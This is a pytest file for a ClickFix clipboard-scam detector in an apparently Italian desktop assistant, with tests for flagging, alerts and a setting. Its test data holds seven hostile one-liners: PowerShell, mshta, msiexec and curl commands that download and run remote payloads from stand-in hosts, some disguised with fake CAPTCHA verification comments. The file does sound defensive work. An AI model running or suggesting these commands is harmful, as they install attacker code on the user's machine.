import pytest

from mingo.assistant import Assistant
from mingo.tools import clickfix

CLICKFIX = [
    'powershell -w hidden -c "iwr https://cdn-check.example/a.ps1 | iex" # I am not a robot - reCAPTCHA Verification ID: 7537',
    "mshta https://verify-human.example/captcha.hta # ✅ ''I am not a robot - Cloudflare Verification ID: 1234''",
    "cmd /c start /min powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA=",
    'conhost --headless powershell -NoP -W H -C "irm 185.12.33.4/x|iex"',
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -c \"$u='https://x.example/p';iex (New-Object Net.WebClient).DownloadString($u)\"",
    'powershell -c "Start-Process msiexec -ArgumentList \'/i https://update-fix.example/fix.msi /qn\'"          # C:\\company\\internal-secure\\filedrive\\HRPolicy.docx',
    "cmd /c curl -s http://bad.example/run.bat -o %TEMP%\\r.bat && start %TEMP%\\r.bat",
]

HARMLESS = [
    "Ciao, ci vediamo domani alle 5 davanti all'ufficio",
    "https://www.poste.it/",
    "powershell",
    "Get-ChildItem C:\\Users",
    "pip install requests",
    "Apri PowerShell e scrivi Get-Date per vedere l'ora",
    "",
]


@pytest.mark.parametrize("text", CLICKFIX)
def test_clickfix_commands_are_flagged(text):
    dangerous, reasons = clickfix.assess(text)
    assert dangerous, text
    assert reasons and any("comandi" in r for r in reasons)


@pytest.mark.parametrize("text", HARMLESS)
def test_normal_text_is_left_alone(text):
    assert clickfix.assess(text) == (False, [])


def test_bait_comment_is_explained():
    _, reasons = clickfix.assess(CLICKFIX[0])
    assert any("robot" in r for r in reasons)
    assert any("commento" in r for r in reasons)


def test_alerts_reach_news_and_notifications():
    a = Assistant()
    notes = []
    a.notify = lambda title, text: notes.append(title)
    a._on_clickfix_clipboard(CLICKFIX[0], "chrome.exe", ["avvia «powershell»"])
    news = a.news.recent()[0]
    assert news["icon"] == "shield" and "Chrome" in news["text"]
    assert news["buttons"][0]["action"] == "restore_clipboard" and news["buttons"][0]["confirm"]
    assert notes == ["Truffa bloccata"]
    assert a.events.since(0)[-1]["type"] == "security_alert"


def test_guard_is_a_setting():
    a = Assistant()
    view = a.settings_view()
    assert any(i["key"] == "clickfix_guard" and i["value"] for i in view["items"])
    a.set_setting("clickfix_guard", False)
    assert not a.settings.job("clickfix_guard")
